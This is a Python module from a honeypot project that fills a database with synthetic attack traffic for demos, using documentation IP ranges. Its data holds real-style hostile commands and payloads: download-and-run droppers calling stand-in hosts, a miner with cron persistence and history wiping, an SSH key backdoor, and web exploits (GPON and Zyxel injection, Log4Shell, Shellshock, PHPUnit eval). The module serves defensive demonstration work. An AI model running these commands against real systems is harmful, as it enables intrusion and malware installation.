"""Fill the database with realistic, clearly synthetic attack data for demos and development.

Every address comes from the IPv4 documentation ranges (RFC 5737) and every ASN from the
documentation ASN range (RFC 5398), and the providers are fictional, so demo data can never
be mistaken for a real attacker. Rows are written with ``sensor = "simulator"`` and
``beeflag simulate --purge`` removes them.
"""

from __future__ import annotations

import logging
import math
import random
import time
import uuid
from collections.abc import Callable, Iterator
from dataclasses import dataclass

from .classify import classify_command, classify_http, extract_urls
from .sensors.fake_shell import FakeShell
from .sensors.http_server import bait
from .sensors.ssh_server import LoginPolicy
from .store import Store

log = logging.getLogger("beeflag.simulate")

SENSOR = "simulator"
TEST_NETS = ("192.0.2.", "198.51.100.", "203.0.113.")
MALWARE_HOSTS = ("203.0.113.66", "198.51.100.23", "192.0.2.144", "203.0.113.201")

# (weight, country code, country, city, latitude, longitude)
LOCATIONS = [
    (18, "CN", "China", "Shanghai", 31.23, 121.47), (8, "CN", "China", "Beijing", 39.90, 116.40),
    (6, "CN", "China", "Guangzhou", 23.13, 113.26),
    (12, "US", "United States", "Ashburn", 39.04, -77.49),
    (5, "US", "United States", "San Francisco", 37.77, -122.42),
    (4, "US", "United States", "Dallas", 32.78, -96.80),
    (7, "RU", "Russia", "Moscow", 55.76, 37.62),
    (3, "RU", "Russia", "Saint Petersburg", 59.93, 30.34),
    (6, "BR", "Brazil", "São Paulo", -23.55, -46.63), (6, "IN", "India", "Mumbai", 19.08, 72.88),
    (3, "IN", "India", "Bengaluru", 12.97, 77.59), (5, "VN", "Vietnam", "Hanoi", 21.03, 105.85),
    (5, "NL", "Netherlands", "Amsterdam", 52.37, 4.90),
    (5, "DE", "Germany", "Frankfurt am Main", 50.11, 8.68),
    (4, "ID", "Indonesia", "Jakarta", -6.21, 106.85),
    (4, "KR", "South Korea", "Seoul", 37.57, 126.98),
    (3, "SG", "Singapore", "Singapore", 1.35, 103.82),
    (3, "HK", "Hong Kong", "Hong Kong", 22.32, 114.17),
    (3, "TW", "Taiwan", "Taipei", 25.03, 121.57),
    (3, "IR", "Iran", "Tehran", 35.69, 51.39), (2, "RO", "Romania", "Bucharest", 44.43, 26.10),
    (2, "FR", "France", "Paris", 48.86, 2.35), (2, "GB", "United Kingdom", "London", 51.51, -0.13),
    (2, "BG", "Bulgaria", "Sofia", 42.70, 23.32), (2, "UA", "Ukraine", "Kyiv", 50.45, 30.52),
    (2, "TR", "Turkey", "Istanbul", 41.01, 28.98),
    (2, "AR", "Argentina", "Buenos Aires", -34.60, -58.38),
    (2, "MX", "Mexico", "Mexico City", 19.43, -99.13), (2, "JP", "Japan", "Tokyo", 35.68, 139.69),
    (2, "TH", "Thailand", "Bangkok", 13.76, 100.50),
    (1, "ZA", "South Africa", "Johannesburg", -26.20, 28.05),
    (1, "EG", "Egypt", "Cairo", 30.04, 31.24), (1, "PK", "Pakistan", "Karachi", 24.86, 67.01),
    (1, "CO", "Colombia", "Bogotá", 4.71, -74.07), (1, "PL", "Poland", "Warsaw", 52.23, 21.01),
    (1, "IT", "Italy", "Milan", 45.46, 9.19), (1, "CA", "Canada", "Toronto", 43.65, -79.38),
    (1, "AU", "Australia", "Sydney", -33.87, 151.21),
]

# Fictional providers on documentation ASNs (RFC 5398)
ORGS = [
    (64496, "Contoso Cloud"), (64497, "Fabrikam Telecom"), (64498, "Northwind Hosting"),
    (64499, "Tailspin Networks"), (64500, "Woodgrove Broadband"),
    (64501, "Adventure Works ISP"), (64502, "Litware Datacenters"),
    (64503, "Proseware Mobile"), (64504, "Wingtip Hosting"), (64505, "Lucerne Internet"),
]

USERNAMES = (["root"] * 30 + ["admin"] * 8 + ["ubuntu"] * 4 + ["user"] * 3 + ["test"] * 3 + [
    "oracle", "postgres", "git", "pi", "guest", "ftpuser", "support", "deploy", "dev", "mysql",
    "hadoop", "ubnt", "debian", "centos", "ec2-user", "steam", "minecraft", "sol", "solana",
    "validator", "es", "elastic", "jenkins", "docker", "nagios", "tomcat", "www", "kafka",
])
PASSWORDS = (["123456"] * 12 + ["password"] * 5 + ["admin"] * 5 + ["root"] * 4 + [
    "12345678", "123456789", "1234", "12345", "qwerty", "1qaz2wsx", "P@ssw0rd", "admin123",
    "root123", "toor", "111111", "000000", "abc123", "test", "changeme", "raspberry",
    "ubuntu", "Passw0rd!", "1q2w3e4r", "zaq12wsx", "qwe123", "123qwe", "Aa123456", "pass",
    "letmein", "welcome1", "Huawei@123", "default", "alpine", "vagrant", "dietpi", "ubnt",
    "1234567890", "Admin@2024", "Root@123", "server", "password123", "P@$$w0rd", "123123",
])
_BASES = ["admin", "root", "server", "test", "user", "oracle", "postgres", "ubuntu", "qwerty",
          "password", "welcome", "dragon", "master", "hello", "linux", "centos", "huawei",
          "default", "support", "monkey", "sunshine", "princess", "admin1", "abc", "zxcvbnm"]
_SUFFIXES = ["1", "12", "123", "1234", "@123", "!", "2023", "2024", "2025", "#", "@2024",
             "123!", "_123", "@1", "321", "888", "666", "!@#"]
# The long tail of guesses bots try, almost none of which the honeypot accepts
LONG_TAIL = sorted({
    variant
    for base in _BASES for suffix in _SUFFIXES
    for variant in (base + suffix, base.capitalize() + suffix)
})

CLIENTS = [
    (30, "SSH-2.0-libssh_0.9.6"), (15, "SSH-2.0-Go"), (12, "SSH-2.0-libssh2_1.10.0"),
    (8, "SSH-2.0-paramiko_3.4.0"), (6, "SSH-2.0-OpenSSH_7.4"), (5, "SSH-2.0-OpenSSH_8.2p1"),
    (4, "SSH-2.0-PUTTY"), (3, "SSH-2.0-AsyncSSH_2.14.0"), (2, "SSH-2.0-libssh_0.10.5"),
    (2, "SSH-2.0-ZGrab ZGrab SSH Survey"), (1, "SSH-2.0-JSCH-0.1.54"),
]
USER_AGENTS = [
    (20, "Mozilla/5.0 zgrab/0.x"),
    (18, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
         "Chrome/120.0.0.0 Safari/537.36"),
    (10, "curl/7.88.1"), (8, "python-requests/2.31.0"), (8, "Go-http-client/1.1"),
    (6, None), (5, "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)"),
    (4, "masscan/1.3 (https://github.com/robertdavidgraham/masscan)"),
    (3, "Mozilla/5.0 (l9explore/1.2.2)"), (3, "Hello, world"),
    (3, "Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36"),
    (2, "Mozilla/5.0 (Windows NT 6.1; WOW64; rv:45.0) Gecko/20100101 Firefox/45.0"),
]

DEMO_KEY = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC0beeflagdemokeyNOTREAL0000000000 mdrfckr"
DEMO_FINGERPRINTS = [
    "SHA256:ZGVtby1rZXktb25lLWJlZWZsYWctbm90LXJlYWwtMDAwMQ",
    "SHA256:ZGVtby1rZXktdHdvLWJlZWZsYWctbm90LXJlYWwtMDAwMg",
    "SHA256:ZGVtby1rZXktdGhyZWUtYmVlZmxhZy1ub3QtcmVhbC0wMw",
]

RECON = [
    "uname -a", "whoami", "cat /proc/cpuinfo | grep name | wc -l", "free -m", "w", "ls -la",
    "nproc", "uname -s -v -n -r -m", "lscpu | grep Model", "df -h", "uptime", "crontab -l",
    "cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'",
    "free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'", "ls -lh $(which ls)",
    "which ls", "top", "cat /etc/os-release", "id", "ps aux",
]


def _playbooks(host: str) -> dict[str, list[str]]:
    return {
        "mirai": [
            "enable", "system", "shell", "sh", "/bin/busybox BEEFLAG",
            r'echo -e "\x61\x75\x74\x68\x5F\x6F\x6B\x0A"',
            f"cd /tmp || cd /var/run || cd /mnt || cd /root || cd /; wget http://{host}/bins.sh;"
            f" chmod 777 bins.sh; sh bins.sh; tftp {host} -c get tftp1.sh; chmod 777 tftp1.sh;"
            " sh tftp1.sh; rm -rf *",
        ],
        "miner": [
            "uname -a", "nproc", "cat /proc/cpuinfo | grep name | wc -l",
            f"cd /tmp; wget -q http://{host}/xmrig.tar.gz -O x.tgz; tar xzf x.tgz",
            "./xmrig -o stratum+tcp://pool.example.net:3333 -u demo-wallet -B --donate-level 1",
            'echo "*/5 * * * * /tmp/.x/run >/dev/null 2>&1" | crontab -',
            "history -c; rm -rf ~/.bash_history; unset HISTFILE",
        ],
        "persistence": [
            "cd ~; chattr -ia .ssh; lockr -ia .ssh",
            f'cd ~ && rm -rf .ssh && mkdir .ssh && echo "{DEMO_KEY}" >> .ssh/authorized_keys'
            " && chmod -R go= ~/.ssh && cd ~",
            'echo "root:Demo#Pass2026"|chpasswd|bash',
        ],
        "dropper": [
            "uname -a; id",
            f"curl -s http://{host}/x.sh -o /tmp/.x.sh || wget -q http://{host}/x.sh -O /tmp/.x.sh",
            "chmod +x /tmp/.x.sh; nohup /tmp/.x.sh >/dev/null 2>&1 &",
            "rm -f /tmp/.x.sh",
        ],
        "recon": [],
    }


# (method, path, query, body, extra headers)
HTTP_PROBES: list[tuple[int, str, str, str, str, dict[str, str]]] = [
    (25, "GET", "/", "", "", {}),
    (12, "GET", "/.env", "", "", {}),
    (6, "GET", "/.git/config", "", "", {}),
    (8, "GET", "/wp-login.php", "", "", {}),
    (4, "POST", "/wp-login.php", "", "log=admin&pwd=admin123&wp-submit=Log+In", {}),
    (3, "POST", "/xmlrpc.php", "", "<?xml version=\"1.0\"?><methodCall><methodName>"
        "wp.getUsersBlogs</methodName></methodCall>", {}),
    (5, "GET", "/phpmyadmin/", "", "", {}),
    (4, "POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "",
        "<?php echo md5(\"beeflag-demo\"); ?>", {}),
    (4, "POST", "/GponForm/diag_Form", "images/",
        "XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=`busybox+wget+http://"
        "203.0.113.66/m.mips+-O+->/tmp/gpon80`;sh+/tmp/gpon80&ipv=0", {}),
    (3, "POST", "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh", "", "echo;id", {}),
    (3, "GET", "/", "", "", {"X-Api-Version": "${jndi:ldap://198.51.100.23:1389/Basic/Demo}"}),
    (3, "GET", "/index.php", "s=/Index/\\think\\app/invokefunction&function=call_user_func_array"
        "&vars[0]=md5&vars[1][]=demo", "", {}),
    (2, "GET", "/shell", "cd+/tmp;rm+-rf+*;wget+http://203.0.113.66/jaws;sh+/tmp/jaws", "", {}),
    (2, "POST", "/boaform/admin/formLogin", "", "username=admin&psd=Feefifofum", {}),
    (2, "GET", "/HNAP1/", "", "", {}),
    (3, "GET", "/actuator/health", "", "", {}),
    (2, "GET", "/server-status", "", "", {}),
    (3, "GET", "/config.json", "", "", {}),
    (2, "GET", "/.aws/credentials", "", "", {}),
    (4, "GET", "/robots.txt", "", "", {}),
    (5, "GET", "/favicon.ico", "", "", {}),
    (3, "GET", "/admin", "", "", {}),
    (3, "GET", "/login", "", "", {}),
    (2, "GET", "/.DS_Store", "", "", {}),
    (2, "GET", "/backup.sql", "", "", {}),
    (2, "GET", "/cgi-bin/luci/;stok=/locale", "form=country&operation=write&country=$(id)", "",
        {}),
    (2, "POST", "/cgi-bin/ViewLog.asp", "", "remote_submit_Flag=1&remote_syslog_Flag=1&"
        "RemoteSyslogSupported=1&LogFlag=0&remote_host=%3bcd+/tmp;wget+http://203.0.113.66/arm7;"
        "chmod+777+arm7;./arm7+zyxel;", {}),
    (2, "GET", "/solr/admin/info/system", "wt=json", "", {}),
    (2, "GET", "/manager/html", "", "", {}),
    (2, "GET", "/", "", "", {"User-Agent": "() { :; }; echo; /bin/bash -c 'id'"}),
    (2, "GET", "/products.php", "id=1%20UNION%20SELECT%20NULL,version(),NULL--", "", {}),
    (1, "GET", "/sftp-config.json", "", "", {}),
    (1, "GET", "/docker-compose.yml", "", "", {}),
]

BEHAVIOURS = [
    (46, "bruteforce"), (16, "web"), (9, "mirai"), (7, "miner"), (6, "persistence"),
    (6, "dropper"), (5, "recon"), (3, "probe"), (2, "tunnel"),
]


@dataclass
class Actor:
    ip: str
    location: tuple
    org: tuple[int, str]
    behaviour: str
    client: str
    user_agent: str | None
    weight: float
    host: str


Step = tuple[float, Callable[[float], None]]


def _weighted(rng: random.Random, items: list[tuple]) -> tuple:
    return rng.choices(items, weights=[i[0] for i in items])[0]


WORLD_SEED = 20261208


class Simulator:
    def __init__(self, store: Store, seed: int | None = None, actors: int = 600):
        self.store = store
        self.rng = random.Random(seed)
        self.policy = LoginPolicy("weak")
        # The cast of attackers is always the same, so an IP keeps its country, network and
        # habits across runs (a backfill followed by --live); only what they do is random.
        cast = random.Random(WORLD_SEED)
        addresses = [f"{net}{n}" for net in TEST_NETS for n in range(1, 255)]
        addresses = [a for a in addresses if a not in MALWARE_HOSTS]
        cast.shuffle(addresses)
        self.actors = [self._actor(ip, cast) for ip in addresses[: min(actors, len(addresses))]]
        self.spikes = []

    @staticmethod
    def _actor(ip: str, rng: random.Random) -> Actor:
        behaviour = _weighted(rng, BEHAVIOURS)[1]
        return Actor(
            ip=ip,
            location=_weighted(rng, LOCATIONS)[1:],
            org=rng.choice(ORGS),
            behaviour=behaviour,
            client=_weighted(rng, CLIENTS)[1],
            user_agent=_weighted(rng, USER_AGENTS)[1],
            weight=rng.paretovariate(1.3),
            host=rng.choice(MALWARE_HOSTS),
        )

    # -- one visit = one attacker action, as a list of timed steps --------------------------

    def _visit(self, actor: Actor) -> Iterator[Step]:
        if actor.behaviour == "web" or (actor.behaviour == "probe" and self.rng.random() < .3):
            yield from self._http_visit(actor)
        else:
            yield from self._ssh_visit(actor)

    def _ssh_visit(self, actor: Actor) -> Iterator[Step]:
        rng, store, sid = self.rng, self.store, uuid.uuid4().hex
        port = rng.randint(20000, 65000)
        base = (sid, SENSOR, actor.ip, port)
        yield 0.0, lambda ts: store.record_ssh_connect(*base, ts=ts)
        yield 0.2, lambda ts: store.record_ssh_client_version(*base, actor.client, ts=ts)
        if actor.behaviour == "probe":
            yield rng.uniform(0.2, 2), lambda ts: store.record_ssh_disconnect(*base, ts=ts)
            return

        wants_shell = actor.behaviour in {"mirai", "miner", "persistence", "dropper", "recon",
                                          "tunnel"}
        if rng.random() < 0.08:
            fingerprint = rng.choice(DEMO_FINGERPRINTS)
            yield 0.3, lambda ts: store.record_ssh_auth(
                *base, method="publickey", username="root", key_type="ssh-rsa",
                key_fingerprint=fingerprint, success=False, ts=ts)

        attempts = rng.randint(1, 6)
        logged_in = None
        for n in range(attempts):
            username = rng.choice(USERNAMES)
            password = rng.choice(PASSWORDS) if rng.random() < 0.08 else rng.choice(LONG_TAIL)
            if wants_shell and n == attempts - 1:
                username, password = rng.choice([("root", "123456"), ("root", "admin"),
                                                 ("admin", "admin"), ("ubuntu", "ubuntu"),
                                                 ("root", "password"), ("pi", "raspberry")])
            success = self.policy.allows(username, password)
            yield rng.uniform(0.4, 3.0), lambda ts, u=username, p=password, s=success: \
                store.record_ssh_auth(*base, method="password", username=u, password=p,
                                      success=s, ts=ts)
            if success:
                logged_in = username
                break

        if logged_in:
            shell = FakeShell("srv-prod-01", logged_in, actor.ip)
            script = list(rng.sample(RECON, k=rng.randint(1, 4)))
            script += _playbooks(actor.host).get(actor.behaviour, [])
            if actor.behaviour == "bruteforce":
                script = script[: rng.randint(0, 2)]
            mode = "exec" if actor.client.startswith(("SSH-2.0-Go", "SSH-2.0-libssh")) and \
                rng.random() < 0.5 else "shell"
            for command in script:
                output, _ = shell.run(command)
                yield rng.uniform(0.3, 4.0), lambda ts, c=command, o=output: \
                    store.record_ssh_command(*base, command=c, output=o, mode=mode,
                                             tags=classify_command(c), urls=extract_urls(c),
                                             ts=ts)
            if actor.behaviour == "tunnel":
                for _ in range(rng.randint(1, 4)):
                    dest = rng.choice(["www.example.com", "mail.example.org", "198.51.100.7",
                                       "api.example.net"])
                    dport = rng.choice([25, 80, 443, 587])
                    yield rng.uniform(0.2, 1.5), lambda ts, d=dest, p=dport: \
                        store.record_ssh_tunnel(*base, dest_host=d, dest_port=p, ts=ts)
        yield rng.uniform(0.3, 5.0), lambda ts: store.record_ssh_disconnect(*base, ts=ts)

    def _http_visit(self, actor: Actor) -> Iterator[Step]:
        rng, store = self.rng, self.store
        port = rng.randint(20000, 65000)
        for _ in range(rng.randint(1, 8)):
            _, method, path, query, body, headers = _weighted(rng, HTTP_PROBES)
            ua = headers.get("User-Agent", actor.user_agent)
            all_headers = {"Host": "203.0.113.10", "Accept": "*/*", **headers}
            if ua:
                all_headers["User-Agent"] = ua
            status = bait(method, path)[0]
            tags = classify_http(method, path, query, body, ua, all_headers)
            yield rng.uniform(0.1, 3.0), lambda ts, m=method, p=path, q=query, b=body, u=ua, \
                h=all_headers, s=status, t=tags: store.record_http_request(
                    SENSOR, actor.ip, port, method=m, path=p, query=q, version="HTTP/1.1",
                    host="203.0.113.10", user_agent=u, headers=h, body=b, status=s, tags=t,
                    ts=ts)

    # -- scheduling ------------------------------------------------------------------------

    def _rate(self, ts: float) -> float:
        hour = time.gmtime(ts).tm_hour + time.gmtime(ts).tm_min / 60
        rate = 1 + 0.55 * math.sin(2 * math.pi * (hour - 2) / 24)
        for start, end, boost in self.spikes:
            if start <= ts < end:
                rate += boost
        return rate

    def _pick_actor(self) -> Actor:
        return self.rng.choices(self.actors, weights=[a.weight for a in self.actors])[0]

    def _geo(self) -> None:
        for actor in self.actors:
            code, country, city, lat, lon = actor.location
            jitter = self.rng.uniform(-0.15, 0.15)
            self.store.set_ip_geo(actor.ip, country_code=code, country=country, city=city,
                                  lat=lat + jitter, lon=lon + jitter, asn=actor.org[0],
                                  as_org=actor.org[1])

    def backfill(self, days: float = 14, visits_per_day: int = 600) -> int:
        """Write ``days`` of history ending now. Returns the number of visits."""
        now = time.time()
        start = now - days * 86400
        self.spikes = []
        for _ in range(max(1, int(days / 4))):
            s = self.rng.uniform(start, now)
            self.spikes.append((s, s + self.rng.uniform(2, 6) * 3600, self.rng.uniform(1.5, 3)))
        peak = 1.55 + max((b for _, _, b in self.spikes), default=0)
        total = int(days * visits_per_day)
        times = []
        while len(times) < total:
            t = self.rng.uniform(start, now - 60)
            if self.rng.random() * peak <= self._rate(t):
                times.append(t)
        for n, t in enumerate(sorted(times), 1):
            for delay, action in self._visit(self._pick_actor()):
                t += delay
                action(min(t, now))
            if n % 1000 == 0:
                log.info("simulated %d/%d visits", n, total)
        self._geo()
        return total

    def live(self, interval: float = 1.5) -> None:
        """Keep producing attacks in real time until interrupted."""
        self._geo()
        log.info("live simulation running, press Ctrl+C to stop")
        while True:
            for delay, action in self._visit(self._pick_actor()):
                time.sleep(min(delay, 1.5))
                action(time.time())
            time.sleep(self.rng.expovariate(1 / interval))


def purge(store: Store) -> int:
    """Delete every row the simulator wrote."""
    with store.conn:
        sessions = "SELECT id FROM ssh_sessions WHERE sensor = ?"
        for table in ("ssh_auth", "ssh_commands", "downloads"):
            store.conn.execute(f"DELETE FROM {table} WHERE session_id IN ({sessions})",
                               (SENSOR,))
        store.conn.execute("DELETE FROM ssh_sessions WHERE sensor = ?", (SENSOR,))
        store.conn.execute("DELETE FROM http_requests WHERE sensor = ?", (SENSOR,))
        deleted = store.conn.execute("DELETE FROM events WHERE sensor = ?", (SENSOR,)).rowcount
        store.conn.execute("DELETE FROM ips WHERE ip NOT IN (SELECT DISTINCT src_ip FROM events)")
    return deleted
